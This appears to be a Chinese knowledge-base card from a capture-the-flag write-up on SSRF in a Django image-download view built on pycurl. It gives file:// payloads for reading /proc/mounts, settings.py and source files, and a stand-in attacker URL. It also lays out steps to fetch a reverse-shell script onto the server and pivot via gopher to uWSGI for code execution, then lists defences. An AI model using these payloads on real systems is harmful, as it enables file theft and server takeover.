---
id: web-generic-ssrf-pycurl-url-download-file-proc-mounts-source-disclosure
title: URL 图片下载功能（pycurl）SSRF：file:// 读任意文件，/proc/mounts 定位 webroot 读 Django settings.py/views.py，下载内容以 uuid 落盘 media 成为可控文件
type: scenario
domain: web
path: web/generic/ssrf
technique: pycurl-url-download-file-proc-mounts-source-disclosure
tags:
- ssrf
- pycurl
- file-protocol
- arbitrary-file-read
- django
- source-disclosure
- proc-mounts
- file-write
- python
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1389
  verified_at: '2026-12-19T17:04:11+08:00'
  notes: 已对照原文及5张图核对：DownloadRemote/ImageForm max_length=512/pycurl.URL 代码、/proc/mounts 挂载表、settings.py 泄露、uuid 落盘 media 与 session 回显均一致；项目名已泛化为 <project>，无 URL/文章ID/赛事名；无 CVE；未验证点：原文未给受影响版本。
url: /docs/web/generic/ssrf/web-generic-ssrf-pycurl-url-download-file-proc-mounts-source-disclosure/
draft: false
kb_aliases:
- pycurl SSRF
- 图片下载 SSRF
- file:// 读 /proc/mounts
- Django settings.py 泄露
- 下载任意文件落盘
- URL 下载功能 SSRF
---

## 一句话结论

“图片 URL 下载”视图把用户提交的 `url` 直接交给 `pycurl.Curl().setopt(pycurl.URL, url)` 且不校验协议，可当 SSRF 用：`file://` 读任意本地文件——先 `file:///proc/mounts` 找挂载点与 webroot，再读 Django 的 `settings.py`、`urls.py`、`views.py`、`server.sh` 等源码（拿 SECRET_KEY 与 uWSGI 部署参数）；下载回来的响应会被原样写到 `MEDIA_ROOT/<Y/m/d>/<uuid>` 并经 session/页面回显，等于同时得到“任意内容文件落盘可读”的原语，供后续 gopher 打本机 uWSGI 时用 `UWSGI_FILE` 加载。

## 原理

- 视图 `DownloadRemote(ImgsMixin, generic.FormView)` 用一个 `ImageForm`（`url = forms.CharField(max_length=512, widget=forms.URLInput())`）接收 URL，`download(url)` 里只做：
  ```python
  c = pycurl.Curl()
  c.setopt(pycurl.URL, url)
  c.setopt(pycurl.TIMEOUT, 10)
  response = c.perform_rb()
  ```
  没有任何 scheme / host / 内网地址校验；pycurl 走 libcurl，天然支持 `file://`、`gopher://`、`http://` 等协议。
- 响应落盘与回显：`generate_path()` 生成 `MEDIA_ROOT/<Y/m/d>` 目录并拼接 `str(uuid.uuid4())` 作文件名（无后缀）→ `open(path,'wb').write(response)` → `models.Image.objects.create(path=url)` → `request.session['imgs'].append(url)`；模板 `index.html` 通过 `ImgsMixin.get_context_data` 取 `imgs` 渲染。所以 `file://` 读到的文件内容会被存进 web 可访问的 media 目录并在页面上以图片路径回显（“盲读”变回显）。下载也不限制后缀，可把任意内容（如 .py 脚本）原样存到服务器上。
- `file:///proc/mounts` 泄露挂载信息，可直接看到 web 目录（例如 `/dev/vda2 /usr/src/<project>/media ext4 ...`、`/usr/src/<project>/static`），从而得到源码绝对路径。
- 顺着路径读 `settings.py`（Django 2.1.3 模板；`SECRET_KEY` 有默认值回退、`DEBUG` 环境变量、`MEDIA_ROOT = BASE_DIR/media`、`DATABASES` 为 sqlite `/tmp/db.sqlite3`）、`urls.py`、`xremote/views.py`、`forms.py`、`server.sh`。
- `server.sh` 暴露部署方式：`exec uwsgi --socket 0.0.0.0:8000 --module <project>.wsgi --chdir ${BASE_DIR} --uid nobody --gid nogroup --cheaper-algo spare --cheaper 2 --cheaper-initial 4 --workers 10 --cheaper-step 1`。`--socket 8000` 是 uWSGI 原生二进制协议（不是 HTTP），这是下一步用 gopher 构造 uWSGI 协议包、借 `UWSGI_FILE` 魔术变量 RCE 的入口。
- `max_length=512` 的表单限制：`url` 字段只允许 512 字节，后续 gopher payload 必须精简到 512 以内（这也是 uWSGI 利用时需要重算包头长度字段的原因）。

## 触发条件

- 站点提供 URL 抓取/图片下载功能，把用户 URL 交给 pycurl（或 libcurl 封装）且未限制协议与内网目标。
- 服务器上存在有价值的本地文件（源码、配置、`/proc/mounts`、`/proc/self/environ` 等）。
- 下载的响应会被保存到攻击者可知/可访问的位置（uuid 文件名回显在页面或 session 中）——本题即 `MEDIA_ROOT` 经静态服务暴露。
- 若目标是打 uWSGI，需要从 `server.sh` 之类文件确认 `--socket` 监听地址端口并能用 `gopher://` 访问。

## 利用步骤

1. 在 Download 输入框提交一个外网可访问图片 URL（如 `http://attacker/1.gif`），确认服务器抓取并回显图片。
2. 提交 `file:///proc/mounts`，页面回显挂载表，找到 web 目录（如 `/usr/src/<project>/media`、`/usr/src/<project>/static`）。
3. 依次读源码：`file:///usr/src/<project>/<project>/settings.py` → `urls.py` → `file:///usr/src/<project>/xremote/views.py` → `forms.py` → `file:///usr/src/<project>/server.sh`，确认 `DownloadRemote.download()` 实现、`max_length=512` 与 uwsgi 启动参数。
4. 利用“下载任意内容并落盘”的能力，远程下载一个反弹 shell 的 .py 或命令脚本，得到其保存路径 `/usr/src/<project>/media/<Y>/<m>/<d>/<uuid>`（页面图片 URL 去掉 media 前缀）。
5. 用 `gopher://` SSRF 向 `127.0.0.1:8000` 发送 uWSGI 协议包（`UWSGI_FILE` 指向上面路径 / `exec://` 直接执行命令），详见关联卡。

## PoC

Download 视图关键代码（下载 + 落盘 + session 回显）：

```python
class DownloadRemote(ImgsMixin, generic.FormView):
    form_class = forms.ImageForm

    def download(self, url):
        try:
            c = pycurl.Curl()
            c.setopt(pycurl.URL, url)
            c.setopt(pycurl.TIMEOUT, 10)
            response = c.perform_rb()
            c.close()
        except pycurl.error:
            response = b''
        return response

    def generate_path(self):
        path = os.path.join(settings.MEDIA_ROOT, dateformat.format(timezone.now(), 'Y/m/d'))
        if not os.path.exists(path):
            os.makedirs(path, 0o755)
        return os.path.join(path, str(uuid.uuid4()))

    @transaction.atomic
    def form_valid(self, form):
        url = form.cleaned_data['url']
        response = self.download(url)
        path = self.generate_path()
        if response:
            with open(path, 'wb') as f:
                f.write(response)
            url = path[len(settings.MEDIA_ROOT)+1:]
            models.Image.objects.create(path=url)
            if 'imgs' not in self.request.session:
                self.request.session['imgs'] = []
            self.request.session['imgs'].append(url)
            self.request.session.modified = True
        return HttpResponseRedirect(self.get_success_url())
```

表单限制与输入示例：

```python
class ImageForm(forms.Form):
    url = forms.CharField(max_length=512, widget=forms.URLInput())
```

```text
url = http://attacker/1.gif               -> 抓取成功并回显
url = file:///proc/mounts                 -> 页面回显挂载表：
      /dev/vda2 /usr/src/<project>/media ext4 rw,relatime,errors=remount-ro,data=ordered 0 0
      /dev/vda2 /usr/src/<project>/static ext4 rw,relatime,errors=remount-ro,data=ordered 0 0
url = file:///usr/src/<project>/<project>/settings.py
url = file:///usr/src/<project>/xremote/views.py
```

`server.sh` 关键行：

```sh
exec uwsgi --socket 0.0.0.0:8000 --module <project>.wsgi --chdir ${BASE_DIR} \
  --uid nobody --gid nogroup --cheaper-algo spare --cheaper 2 --cheaper-initial 4 \
  --workers 10 --cheaper-step 1
```

## 变体与关联

- 主链续接：[[web-generic-ssrf-gopher-uwsgi-protocol-uwsgi-file-appid-rce]]（gopher 打 127.0.0.1:8000 uWSGI 原生协议，`UWSGI_FILE`/`UWSGI_APPID`/`exec://` → RCE）。
- 同类 `file://` SSRF 任意读：[[web-generic-ssrf-image-proxy-url-param-file-scheme-arbitrary-read]]、[[web-generic-ssrf-php-curl-get-file-scheme-config-read]]、[[web-generic-ssrf-beiyun-cms-user-post-curl-file-scheme]]、[[web-generic-ssrf-image-extract-curl-file-scheme-file-write-persist]]。
- 变体：`file:///proc/self/environ`、`file:///proc/self/cmdline` 取环境变量与启动命令；读 `settings.py` 拿 `SECRET_KEY` 后可伪造 Django session。
- 边界：`pycurl.TIMEOUT` 10 秒；异常被 `except pycurl.error` 吞掉返回空内容；写入目标是 `MEDIA_ROOT/<Y/m/d>/<uuid>` 无法自选路径/文件名；新版 libcurl 对 gopher 等协议可能收紧，需目标环境的 pycurl 版本支持。

## 检测与防御

- 校验 URL scheme 白名单（只允许 http/https）并对解析后的 host 做内网/环回/元数据地址阻断（防 DNS 重绑）；不要用 `pycurl.URL` 直接吃用户输入。
- 下载内容不要落入 web 可访问目录、不要用无后缀 uuid 文件名且对目录加 `noexec`/静态服务不解析；`file://` 读到的内容不能回显给用户（错误不回显）。
- 对 `MEDIA_ROOT` 目录做权限约束，并收紧 uWSGI 的 `UWSGI_FILE`/魔术变量与运行账号（`--uid nobody` 下仍可读文件）。
- 检测：日志里出现 `file://`、`gopher://` 协议 URL；页面/数据库中异常大或非图片的 media 文件。
